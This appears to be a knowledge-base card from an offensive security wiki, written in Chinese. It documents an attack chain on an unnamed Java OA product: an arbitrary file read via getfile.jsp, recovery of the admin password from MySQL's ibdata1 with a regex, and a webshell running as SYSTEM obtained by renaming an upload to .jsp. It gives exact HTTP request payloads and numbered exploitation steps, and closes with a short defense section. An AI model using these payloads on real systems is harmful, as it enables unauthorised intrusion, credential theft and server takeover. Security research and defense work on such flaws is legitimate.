---
id: web-generic-file-inclusion-mysql-ibdata1-admin-plaintext-password
title: 任意文件读取读 MySQL ibdata1：正则恢复 admin 账号 MD5 与明文密码，登录后台经网盘重命名 JSP 拿 SYSTEM（OA 案例）
type: scenario
domain: web
path: web/generic/file-inclusion
technique: mysql-ibdata1-credential-recovery
tags:
- java
- oa
- arbitrary-file-read
- mysql
- innodb
- credential
- password
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V938
  verified_at: '2026-11-18T00:43:55+08:00'
  notes: 已对照 8724 原文与 12 图核对：一键安装目录含 mysql5.1.46/oa/tomcat（图01）、getfile.jsp 中 user 非空跳过 isUserPrivValid（图04）与 filename+'.'+extname、prop=activex 前缀、FileInputStream 拼接（图05）、请求回显 jsp 源码（图06）、下载 mysql5.1.46/data/ibdata1 50.0MB（图07）、正则 admin([a-f\d]{32}|[A-F\d]{32}) 命中 admin e10adc3949ba59abbe56e057f20f883e 123456（图08）、后台云盘重命名（图09/10）、日志落盘 upfile/file_netdisk/admin 与重命名 jpg→jsp（图11）、访问 111.jsp 回显 nt authority\system（图12）均一致。未验证点：PoC 未在本机复测；原文未点名产品与版本（图06 仅见 com.redmoon.oa），未设 affected_versions；网盘重命名细节仅 UI+日志证据，接口实现未展示。查重：dedup 报告 recommendation=new，0 duplicate，最高外部候选 file-read-mlocate-ibd-credential-harvest cos 0.889（读 .ibd 提配置凭据，与本卡直读 ibdata1 提 admin 明文口令+后台 getshell 不同链）；复用的 getfile.jsp 读取入口已由 web-generic-file-inclusion-oa-getfile-mappingaddress 覆盖（user 非空绕过一致），网盘路径由 web-generic-file-upload-oa-skey-filecase-netdisk-notice 覆盖，两项跳过成立。dup-scan.json 无涉及本卡 pair。
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-mysql-ibdata1-admin-plaintext-password/
draft: false
kb_aliases:
- ibdata1 提密码
- MySQL 数据文件提取账号
- MD5 与明文同存
- oa 后台接管
- 网盘重命名 jsp
---

## 一句话结论

当站点存在任意文件读取、且 Web 主机同时运行老版本 MySQL（5.x，数据目录可被读取）时，可直接下载 `mysql/data/ibdata1`（InnoDB 系统表空间，内含各表数据页），在二进制里用正则 `admin([a-f\d]{32}|[A-F\d]{32})` 定位 admin 的 32 位 MD5 及其后紧跟的明文密码（该 OA 的用户表同时保存 MD5 与明文）；拿到口令登录后台后，利用网盘“上传后可重命名为 .jsp”的缺陷落地 webshell，获得 `nt authority\system` 权限。

## 原理

- **任意文件读取是入口**：该 OA 的 `public/getfile.jsp` 只把 `user` 参数与空串比较，`user` 非空即跳过 `privilege.isUserPrivValid` 检查；`prop=activex` 时路径前缀固定为 `activex/`，`filename`/`extname` 可控，可 `../` 跳出 Web 目录读取服务器任意文件（见 [[web-generic-file-inclusion-oa-getfile-mappingaddress]]）。
- **ibdata1 含表数据**：MySQL 5.x 默认 InnoDB 系统表空间 `ibdata1` 存放数据字典与（未开启 `innodb_file_per_table` 时的）各表数据页；数据以行记录形式存在于文件中，二进制中可直接搜索到连续的字符串列值。
- **MD5 与明文同存**：该 OA 的用户表设计把密码的 MD5 与明文一起保存，因此二元组“admin + 32 位 hex + 明文”在数据页中连续出现；正则 `admin([a-f\d]{32}|[A-F\d]{32})` 先命中 MD5，其后紧跟的字符串通常即为明文口令（案例为 `admin e10adc3949ba59abbe56e057f20f883e 123456`）。
- **后台网盘重命名 getshell**：登录后“我的云盘”允许上传任意文件并执行“重命名”；重命名接口不限制新后缀，把已上传的图片改名成 `.jsp` 即落在 Web 可访问的 `upfile/file_netdisk/admin/` 下，容器按 JSP 解析执行（该 OA 的 netdisk 上传/路径细节见 [[web-generic-file-upload-oa-skey-filecase-netdisk-notice]]）。

## 触发条件

- 存在可读服务器绝对/相对路径的任意文件读取点。
- MySQL 5.x 数据目录与 Web 服务同机，且应用进程有读权限（安装包一键部署的老 OA 常见，如 `mysql5.1.46/data/`）。
- 目标用户表同时保存 MD5 与明文口令（老 OA 常见设计），或至少能从数据文件中恢复出可用的口令哈希/明文。
- 能访问后台登录与网盘功能；重命名接口不校验后缀。

## 利用步骤

1. 确认文件读取：`GET /oa/public/getfile.jsp?user=1&prop=activex&filename=../public/getfile&extname=jsp`，能回显 JSP 源码即成功。
2. 下载 InnoDB 系统表空间（案例约 50MB）：`GET /oa/public/getfile.jsp?user=1&prop=activex&filename=../../mysql5.1.46/data/ibdata1&extname=`；路径按目标安装目录调整。
3. 用 UTF-8 打开下载文件，正则搜索 `admin([a-f\d]{32}|[A-F\d]{32})`，取最后一处命中，MD5 之后的可见字符串即明文口令。
4. 用 admin + 明文（或 MD5）登录后台，进入“我的云盘”。
5. 上传任意文件（如 `11111111111111.jpg`），对文件执行“重命名”，新文件名改为 `xxx.jsp`；确认落盘路径 `upfile/file_netdisk/admin/xxx.jsp`。
6. 访问 `/oa/upfile/file_netdisk/admin/xxx.jsp`，执行命令（案例回显 `nt authority\system`）。

## PoC

```http
GET /oa/public/getfile.jsp?user=1&prop=activex&filename=../../mysql5.1.46/data/ibdata1&extname= HTTP/1.1
Host: target:8088
```

```text
# 对下载到的 ibdata1 做二进制正则检索（UTF-8/单字节方式打开）
admin([a-f\d]{32}|[A-F\d]{32})
# 命中示例：admin e10adc3949ba59abbe56e057f20f883e 123456
```

```text
# 后台网盘
上传 11111111111111.jpg -> 重命名为 xxx.jsp
访问 /oa/upfile/file_netdisk/admin/xxx.jsp -> nt authority\system
```

## 变体与关联

- **其它数据文件**：开启 `innodb_file_per_table` 时改读对应表的 `.ibd`；MyISAM 读 `.MYD`；也可读 `mysql` 库的 `user.MYD` 等权限表（MySQL 旧版本）。同类思路（mlocate.db 定位 + `.ibd` 批量提取 Nacos/AKSK 等凭据）见 [[file-read-mlocate-ibd-credential-harvest]]；本卡为已知安装路径直读 `ibdata1` + admin 的 MD5/明文正则，且链路延伸到后台 getshell。
- **其它凭据源**：同一文件读取还可读 `WEB-INF/config_sso.xml`（3DES key）、数据库配置文件，见 [[web-generic-file-inclusion-oa-getfile-mappingaddress]]；ibdata1 的价值在于直接拿到业务账号口令本身。
- **后台 getshell 变体**：除网盘重命名外，该 OA 还有 filecase/netdisk/notice 直传与 skey 伪造链，见 [[web-generic-file-upload-oa-skey-filecase-netdisk-notice]]。
- **边界**：数据库不在同机/不可读、MySQL 已清理明文、后台重命名限制后缀或上传目录禁止脚本执行时，该链不成立。

## 检测与防御

- **文件读取**：路径参数白名单化 + `getCanonicalPath()` 校验，禁止 `..` 与绝对路径；`user` 等身份参数不作为鉴权依据。
- **数据库**：Web 与数据库分离部署，数据库文件不对 Web 进程可读；避免明文存储口令，使用强哈希（bcrypt/argon2）。
- **上传/重命名**：重命名接口同样执行后缀白名单；上传目录禁止脚本解析。
- **检测**：下载响应中出现大体积二进制（ibdata1/ibd/MYD）、URL 中含 `ibdata1`、`../mysql`；后台短时间内出现文件重命名为脚本后缀；`upfile/file_netdisk` 下新增 JSP 被执行。
